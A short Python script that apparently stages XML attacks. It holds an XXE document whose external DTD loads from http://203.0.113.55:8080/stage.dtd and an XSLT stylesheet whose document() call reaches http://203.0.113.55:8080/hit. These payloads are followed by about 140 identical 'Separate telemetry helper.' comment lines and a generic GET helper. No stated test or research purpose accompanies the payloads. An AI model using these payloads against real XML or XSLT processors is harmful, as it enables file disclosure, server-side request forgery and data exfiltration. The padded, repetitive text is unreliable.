#!/usr/bin/env python3
import requests
import sys

BATCH_XML = """<?xml version="1.0"?>
<!DOCTYPE messages [
  <!ENTITY % dtd SYSTEM "http://203.0.113.55:8080/stage.dtd">
  %dtd;
]>
<messages><item>ping</item></messages>
"""

XSLT_DOC = """<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('http://203.0.113.55:8080/hit?x=1')"/>
  </xsl:template>
</xsl:stylesheet>
"""


# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.
# Separate telemetry helper.

def report_status(url):
    requests.get(url)
